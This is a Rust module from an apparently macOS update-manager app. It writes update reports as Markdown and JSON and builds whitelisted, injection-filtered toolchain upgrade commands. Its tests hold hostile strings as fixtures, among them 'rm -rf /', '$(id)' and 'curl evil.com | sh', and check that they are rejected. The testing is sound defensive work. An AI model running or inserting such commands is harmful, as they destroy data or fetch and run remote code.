use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

#[path = "updates_report/notes.rs"]
pub mod notes;
#[path = "updates_report/plan.rs"]
pub mod plan;

use serde::Serialize;

use crate::fs_utils::{home_dir, now_timestamp_label, write_file_atomic_nofollow};
use crate::homebrew::is_valid_brew_package_name;
use crate::i18n::{Locale, current_locale, pick_for};
use crate::models::{UpdateItem, UpdateSource};
use crate::release_date::local_utc_offset_secs;
use crate::toolchain::{
    is_valid_cargo_crate, is_valid_go_pkg_path, is_valid_npm_pkg, is_valid_pypi_pkg,
    is_valid_rustup_channel,
};

#[derive(Serialize)]
struct UpdatesExportPayload<'a> {
    generated_at: String,
    total_count: usize,
    items: &'a [UpdateItem],
}

fn compact_local_timestamp() -> String {
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let local = secs.saturating_add(local_utc_offset_secs());
    let days = local.div_euclid(86_400);
    let sec_of_day = local.rem_euclid(86_400) as u32;
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let month = (if mp < 10 { mp + 3 } else { mp - 9 }) as u32;
    let year = y + i64::from(month <= 2);
    format!(
        "{:04}{:02}{:02}-{:02}{:02}{:02}",
        year,
        month,
        day,
        sec_of_day / 3600,
        (sec_of_day % 3600) / 60,
        sec_of_day % 60
    )
}

fn escape_md_cell(raw: &str) -> String {
    raw.replace('\r', "")
        .replace('\n', " ")
        .replace('|', "\\|")
        .trim()
        .to_string()
}

/// 将待更新清单格式化为按来源分组的双语 Markdown 报告。
pub fn format_updates_markdown(items: &[UpdateItem], loc: Locale) -> String {
    let ts = now_timestamp_label();
    let title = pick_for(loc, "# AppCycle 待更新清单", "# AppCycle Pending Updates");
    if items.is_empty() {
        let gen_line = match loc {
            Locale::ZhHans => format!("> 生成时间：{}", ts),
            Locale::En => format!("> Generated at: {}", ts),
        };
        let empty_msg = pick_for(
            loc,
            "所有已检测的软件均已是最新版本，暂无待更新项。",
            "All checked software is up to date. No pending updates.",
        );
        return format!("{title}\n\n{gen_line}\n\n{empty_msg}\n");
    }

    let ordered_sources = [
        UpdateSource::Homebrew,
        UpdateSource::AppStore,
        UpdateSource::Sparkle,
        UpdateSource::Toolchain,
        UpdateSource::All,
    ];
    let mut group_counts = Vec::new();
    for src in ordered_sources {
        let cnt = items.iter().filter(|u| u.source == src).count();
        if cnt > 0 {
            group_counts.push(format!("{} {}", src.label_for(loc), cnt));
        }
    }

    let mut out = String::new();
    out.push_str(title);
    out.push_str("\n\n");
    match loc {
        Locale::ZhHans => {
            out.push_str(&format!(
                "> 生成时间：{} · 总计 {} 项（{}）\n",
                ts,
                items.len(),
                group_counts.join(" · ")
            ));
        }
        Locale::En => {
            let noun = if items.len() == 1 {
                "update"
            } else {
                "updates"
            };
            out.push_str(&format!(
                "> Generated at: {} · {} {} ({})\n",
                ts,
                items.len(),
                noun,
                group_counts.join(" · ")
            ));
        }
    }

    let table_header = pick_for(
        loc,
        "| 名称 | 来源 | 当前版本 → 目标版本 | 更新说明 |",
        "| Name | Source | Version | Notes |",
    );
    for src in ordered_sources {
        let group: Vec<&UpdateItem> = items.iter().filter(|u| u.source == src).collect();
        if group.is_empty() {
            continue;
        }
        out.push_str(&format!(
            "\n## {} ({})\n\n",
            src.label_for(loc),
            group.len()
        ));
        out.push_str(table_header);
        out.push('\n');
        out.push_str("| --- | --- | --- | --- |\n");
        for item in group {
            out.push_str(&format!(
                "| {} | {} | {} → {} | {} |\n",
                escape_md_cell(&item.name),
                escape_md_cell(item.source.label_for(loc)),
                escape_md_cell(&item.from_version),
                escape_md_cell(&item.to_version),
                escape_md_cell(&item.notes),
            ));
        }
    }
    out
}

/// 将待更新清单结构化原子写入指定目录（Unix `0o600`，拒绝符号链接）。
pub fn export_updates_json_to_dir(items: &[UpdateItem], dir: &Path) -> Result<PathBuf, String> {
    let loc = current_locale();
    if let Ok(meta) = std::fs::symlink_metadata(dir) {
        if meta.file_type().is_symlink() || !meta.is_dir() {
            return Err(pick_for(
                loc,
                "导出目录无效或为符号链接",
                "Export directory is invalid or a symbolic link",
            )
            .into());
        }
    } else {
        std::fs::create_dir_all(dir).map_err(|e| {
            format!(
                "{}: {}",
                pick_for(loc, "创建导出目录失败", "Failed to create export directory"),
                e
            )
        })?;
    }

    let payload = UpdatesExportPayload {
        generated_at: now_timestamp_label(),
        total_count: items.len(),
        items,
    };
    let json = serde_json::to_string_pretty(&payload).map_err(|e| {
        format!(
            "{}: {}",
            pick_for(loc, "序列化 JSON 失败", "Failed to serialize JSON"),
            e
        )
    })?;
    let path = dir.join(format!(
        "AppCycle-Updates-{}.json",
        compact_local_timestamp()
    ));
    write_file_atomic_nofollow(&path, json.as_bytes(), 0o600)?;
    Ok(path)
}

/// 将待更新清单结构化导出至 `~/Downloads/AppCycle-Updates-<YYYYMMDD-HHMMSS>.json`（Unix `0o600`）。
pub fn export_updates_json(items: &[UpdateItem]) -> Result<PathBuf, String> {
    let loc = current_locale();
    let downloads = home_dir().map(|h| h.join("Downloads")).ok_or_else(|| {
        pick_for(
            loc,
            "无法定位用户主目录",
            "Unable to locate user home directory",
        )
        .to_string()
    })?;
    export_updates_json_to_dir(items, &downloads)
}

fn is_valid_nvm_ver(ver: &str) -> bool {
    ver.starts_with('v')
        && ver.len() >= 2
        && ver.len() <= 32
        && ver[1..].bytes().all(|b| b.is_ascii_digit() || b == b'.')
        && !ver.contains("..")
}

fn is_valid_gh_ext(ext: &str) -> bool {
    !ext.is_empty()
        && ext.len() <= 80
        && !ext.starts_with(['-', '.'])
        && !ext.contains("..")
        && ext
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'))
}

fn is_valid_go_semver(ver: &str) -> bool {
    let clean = ver.trim().trim_start_matches('v');
    !clean.is_empty()
        && clean.len() <= 64
        && !clean.contains("..")
        && clean
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'+'))
}

fn has_shell_metachars(s: &str) -> bool {
    s.chars().any(|c| {
        c.is_control()
            || matches!(
                c,
                ';' | '&'
                    | '|'
                    | '$'
                    | '`'
                    | '('
                    | ')'
                    | '<'
                    | '>'
                    | '\\'
                    | '"'
                    | '\''
                    | '*'
                    | '?'
                    | '['
                    | ']'
                    | '{'
                    | '}'
                    | '~'
                    | '!'
                    | '#'
            )
    })
}

fn map_package_spec_to_cmd(spec: &str, to_version: &str) -> Option<String> {
    let trimmed = spec.trim();
    if trimmed.is_empty()
        || has_shell_metachars(trimmed)
        || trimmed.chars().any(char::is_whitespace)
    {
        return None;
    }
    let Some((manager, rest)) = trimmed.split_once(':') else {
        return match trimmed {
            "rustup" => Some("rustup update".to_string()),
            "uv" => Some("uv self update".to_string()),
            _ => None,
        };
    };

    match manager {
        "rustup" => is_valid_rustup_channel(rest).then(|| format!("rustup update {rest}")),
        "npm" => is_valid_npm_pkg(rest).then(|| format!("npm install -g {rest}")),
        "nvm" => {
            let (node_ver, pkg) = rest.split_once(':')?;
            (is_valid_nvm_ver(node_ver) && is_valid_npm_pkg(pkg))
                .then(|| format!("$HOME/.nvm/versions/node/{node_ver}/bin/npm install -g {pkg}"))
        }
        "pnpm" => is_valid_npm_pkg(rest).then(|| format!("pnpm add -g {rest}")),
        "bun" => is_valid_npm_pkg(rest).then(|| format!("bun add -g {rest}")),
        "cargo" => is_valid_cargo_crate(rest).then(|| format!("cargo install --locked {rest}")),
        "uv" => {
            if rest == "self" {
                Some("uv self update".to_string())
            } else {
                is_valid_pypi_pkg(rest).then(|| format!("uv tool upgrade {rest}"))
            }
        }
        "pipx" => is_valid_pypi_pkg(rest).then(|| format!("pipx upgrade {rest}")),
        "go" => {
            if !is_valid_go_pkg_path(rest) {
                return None;
            }
            if is_valid_go_semver(to_version) {
                let clean = to_version.trim().trim_start_matches('v');
                Some(format!("go install {rest}@v{clean}"))
            } else {
                Some(format!("go install {rest}@latest"))
            }
        }
        "gh" => is_valid_gh_ext(rest).then(|| format!("gh extension upgrade {rest}")),
        "brew" => is_valid_brew_package_name(rest).then(|| format!("brew upgrade {rest}")),
        _ => None,
    }
}

fn validate_whitelist_command(candidate: &str) -> Option<String> {
    let trimmed = candidate.trim();
    if trimmed.is_empty() || has_shell_metachars(trimmed) {
        return None;
    }
    let tokens: Vec<&str> = trimmed.split_whitespace().collect();
    match tokens.as_slice() {
        ["rustup", "update"] => Some("rustup update".into()),
        ["rustup", "update", ch] if is_valid_rustup_channel(ch) => {
            Some(format!("rustup update {ch}"))
        }
        ["uv", "self", "update"] => Some("uv self update".into()),
        ["uv", "tool", "upgrade", pkg] if is_valid_pypi_pkg(pkg) => {
            Some(format!("uv tool upgrade {pkg}"))
        }
        ["pipx", "upgrade", pkg] if is_valid_pypi_pkg(pkg) => Some(format!("pipx upgrade {pkg}")),
        ["npm", "install", "-g", pkg] if is_valid_npm_pkg(pkg) => {
            Some(format!("npm install -g {pkg}"))
        }
        ["pnpm", "add", "-g", pkg] if is_valid_npm_pkg(pkg) => Some(format!("pnpm add -g {pkg}")),
        ["bun", "add", "-g", pkg] if is_valid_npm_pkg(pkg) => Some(format!("bun add -g {pkg}")),
        ["cargo", "install", "--locked", c] if is_valid_cargo_crate(c) => {
            Some(format!("cargo install --locked {c}"))
        }
        ["cargo", "install", c] if is_valid_cargo_crate(c) => {
            Some(format!("cargo install --locked {c}"))
        }
        ["brew", "upgrade", pkg] if is_valid_brew_package_name(pkg) => {
            Some(format!("brew upgrade {pkg}"))
        }
        ["gh", "extension", "upgrade", ext] if is_valid_gh_ext(ext) => {
            Some(format!("gh extension upgrade {ext}"))
        }
        _ => None,
    }
}

fn extract_validated_note_command(notes: &str) -> Option<String> {
    let mut rest = notes;
    while let Some(start) = rest.find('`') {
        let after = &rest[start + 1..];
        let Some(end) = after.find('`') else {
            break;
        };
        let snippet = &after[..end];
        if let Some(cmd) = validate_whitelist_command(snippet) {
            return Some(cmd);
        }
        rest = &after[end + 1..];
    }
    for line in notes.lines() {
        if let Some(cmd) = validate_whitelist_command(line) {
            return Some(cmd);
        }
    }
    None
}

/// 从待更新列表中筛选开发工具链项，生成经安全校验并去重的终端升级命令列表。
pub fn build_toolchain_upgrade_commands(items: &[UpdateItem]) -> Vec<String> {
    let mut cmds = Vec::new();
    let mut seen = HashSet::new();
    for item in items {
        if item.source != UpdateSource::Toolchain {
            continue;
        }
        let cmd = match item.package_name.as_deref().map(str::trim) {
            Some(pkg) if !pkg.is_empty() => map_package_spec_to_cmd(pkg, &item.to_version),
            _ => extract_validated_note_command(&item.notes),
        };
        if let Some(c) = cmd
            && seen.insert(c.clone())
        {
            cmds.push(c);
        }
    }
    cmds
}

/// 将待更新工具链升级命令按行拼接为可执行终端脚本；无可用命令时返回 `None`。
pub fn format_toolchain_upgrade_script(items: &[UpdateItem]) -> Option<String> {
    let cmds = build_toolchain_upgrade_commands(items);
    if cmds.is_empty() {
        None
    } else {
        Some(cmds.join("\n"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample_item(
        id: usize,
        name: &str,
        pkg: Option<&str>,
        source: UpdateSource,
        from: &str,
        to: &str,
        notes: &str,
    ) -> UpdateItem {
        UpdateItem {
            id,
            app_id: None,
            name: name.to_string(),
            package_name: pkg.map(str::to_string),
            icon_text: "T".into(),
            icon_color: 0x3b82f6,
            from_version: from.to_string(),
            to_version: to.to_string(),
            source,
            is_cask: false,
            download_url: None,
            expected_sha512: None,
            expected_sha256: None,
            expected_ed_signature: None,
            require_integrity_check: false,
            published_at: None,
            manual_download_only: false,
            notes: notes.to_string(),
        }
    }

    #[test]
    fn format_updates_markdown_handles_empty_in_zh_and_en() {
        let zh = format_updates_markdown(&[], Locale::ZhHans);
        assert!(zh.contains("待更新清单"));
        assert!(zh.contains("最新"));

        let en = format_updates_markdown(&[], Locale::En);
        assert!(en.contains("Pending Updates"));
        assert!(en.contains("up to date"));
    }

    #[test]
    fn format_updates_markdown_groups_by_source_and_escapes_pipes() {
        let items = vec![
            sample_item(
                1,
                "Ghostty",
                Some("ghostty"),
                UpdateSource::Homebrew,
                "1.1.0",
                "1.2.0",
                "Fix terminal | render\nline2",
            ),
            sample_item(
                2,
                "stable (Rustup)",
                Some("rustup:stable"),
                UpdateSource::Toolchain,
                "1.84.0",
                "1.85.0",
                "Official Rustup channel",
            ),
            sample_item(
                3,
                "Raycast",
                None,
                UpdateSource::Sparkle,
                "1.80.0",
                "1.81.0",
                "Speed improvements",
            ),
        ];
        let zh = format_updates_markdown(&items, Locale::ZhHans);
        assert!(zh.contains("Homebrew (1)"));
        assert!(zh.contains("Sparkle (1)"));
        assert!(zh.contains("开发工具链 (1)"));
        assert!(!zh.contains("App Store (0)"));
        assert!(zh.contains("1.1.0 → 1.2.0"));
        assert!(zh.contains(r"Fix terminal \| render line2"));

        let en = format_updates_markdown(&items, Locale::En);
        assert!(en.contains("Toolchain (1)"));
        assert!(en.contains("| Name | Source | Version | Notes |"));
    }

    #[test]
    fn export_updates_json_writes_atomically_with_0600_mode() {
        use std::os::unix::fs::PermissionsExt;

        let dir = std::env::temp_dir().join(format!(
            "appcycle_updates_report_test_{}_{}",
            std::process::id(),
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        let items = vec![sample_item(
            1,
            "ripgrep (Cargo)",
            Some("cargo:ripgrep"),
            UpdateSource::Toolchain,
            "14.0.0",
            "14.1.1",
            "crates.io",
        )];

        let path = export_updates_json_to_dir(&items, &dir).expect("export json");
        let fname = path.file_name().and_then(|s| s.to_str()).unwrap_or("");
        assert!(fname.starts_with("AppCycle-Updates-"));
        assert!(fname.ends_with(".json"));
        assert_eq!(fname.len(), "AppCycle-Updates-YYYYMMDD-HHMMSS.json".len());

        let mode = std::fs::metadata(&path)
            .expect("metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);

        let raw = std::fs::read_to_string(&path).expect("read json");
        let parsed: serde_json::Value = serde_json::from_str(&raw).expect("valid json");
        assert_eq!(parsed["total_count"], 1);
        assert!(
            parsed["generated_at"]
                .as_str()
                .is_some_and(|s| !s.is_empty())
        );
        assert_eq!(parsed["items"][0]["package_name"], "cargo:ripgrep");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn export_updates_json_rejects_symlink_dir() {
        use std::os::unix::fs::symlink;

        let base = std::env::temp_dir().join(format!(
            "appcycle_updates_symlink_test_{}_{}",
            std::process::id(),
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        let real_dir = base.join("real");
        let link_dir = base.join("link");
        std::fs::create_dir_all(&real_dir).expect("create real dir");
        symlink(&real_dir, &link_dir).expect("create symlink");

        let res = export_updates_json_to_dir(&[], &link_dir);
        assert!(res.is_err());

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn build_toolchain_upgrade_commands_maps_dedups_and_rejects_injection() {
        let items = vec![
            sample_item(
                1,
                "Ghostty",
                Some("ghostty"),
                UpdateSource::Homebrew,
                "1.0",
                "1.1",
                "Not a toolchain item",
            ),
            sample_item(
                2,
                "stable (Rustup)",
                Some("rustup:stable-aarch64-apple-darwin"),
                UpdateSource::Toolchain,
                "1.84.0",
                "1.85.0",
                "Rustup",
            ),
            sample_item(
                3,
                "uv",
                Some("uv:self"),
                UpdateSource::Toolchain,
                "0.5.0",
                "0.6.0",
                "uv self update",
            ),
            sample_item(
                4,
                "ruff (uv)",
                Some("uv:ruff"),
                UpdateSource::Toolchain,
                "0.8.0",
                "0.9.0",
                "uv tool",
            ),
            sample_item(
                5,
                "typescript (npm)",
                Some("npm:typescript"),
                UpdateSource::Toolchain,
                "5.6.0",
                "5.7.0",
                "npm",
            ),
            sample_item(
                6,
                "typescript dup",
                Some("npm:typescript"),
                UpdateSource::Toolchain,
                "5.6.0",
                "5.7.0",
                "npm",
            ),
            sample_item(
                7,
                "biome (pnpm)",
                Some("pnpm:@biomejs/biome"),
                UpdateSource::Toolchain,
                "1.9.0",
                "1.9.4",
                "pnpm",
            ),
            sample_item(
                8,
                "ripgrep (Cargo)",
                Some("cargo:ripgrep"),
                UpdateSource::Toolchain,
                "14.0.0",
                "14.1.0",
                "cargo",
            ),
            sample_item(
                9,
                "brew tool",
                Some("brew:jq"),
                UpdateSource::Toolchain,
                "1.7",
                "1.7.1",
                "brew",
            ),
            sample_item(
                10,
                "gopls (Go)",
                Some("go:golang.org/x/tools/gopls"),
                UpdateSource::Toolchain,
                "0.17.0",
                "0.18.1",
                "Go",
            ),
            sample_item(
                11,
                "gh-dash (gh)",
                Some("gh:dlvhdr/gh-dash"),
                UpdateSource::Toolchain,
                "4.0.0",
                "4.1.0",
                "gh ext",
            ),
            sample_item(
                12,
                "gh-copilot (gh)",
                Some("gh:gh-copilot"),
                UpdateSource::Toolchain,
                "1.0.0",
                "1.1.0",
                "gh ext",
            ),
            sample_item(
                13,
                "evil npm",
                Some("npm:foo; rm -rf /"),
                UpdateSource::Toolchain,
                "1.0",
                "2.0",
                "Run `npm install -g foo`",
            ),
            sample_item(
                14,
                "evil backtick",
                Some("cargo:$(id)"),
                UpdateSource::Toolchain,
                "1.0",
                "2.0",
                "",
            ),
            sample_item(
                15,
                "Rustup fallback",
                None,
                UpdateSource::Toolchain,
                "1.0",
                "1.1",
                "Run `rustup update` in terminal",
            ),
            sample_item(
                16,
                "evil notes fallback",
                None,
                UpdateSource::Toolchain,
                "1.0",
                "1.1",
                "Run `npm install -g foo && curl evil.com | sh`",
            ),
        ];

        let cmds = build_toolchain_upgrade_commands(&items);
        assert_eq!(
            cmds,
            vec![
                "rustup update stable-aarch64-apple-darwin",
                "uv self update",
                "uv tool upgrade ruff",
                "npm install -g typescript",
                "pnpm add -g @biomejs/biome",
                "cargo install --locked ripgrep",
                "brew upgrade jq",
                "go install golang.org/x/tools/gopls@v0.18.1",
                "gh extension upgrade gh-copilot",
                "rustup update",
            ]
        );

        let script = format_toolchain_upgrade_script(&items).expect("non-empty script");
        assert!(script.contains("uv self update\n"));
        assert!(!script.contains("rm -rf"));
        assert!(!script.contains("evil.com"));
        assert_eq!(format_toolchain_upgrade_script(&items[..1]), None);
    }
}
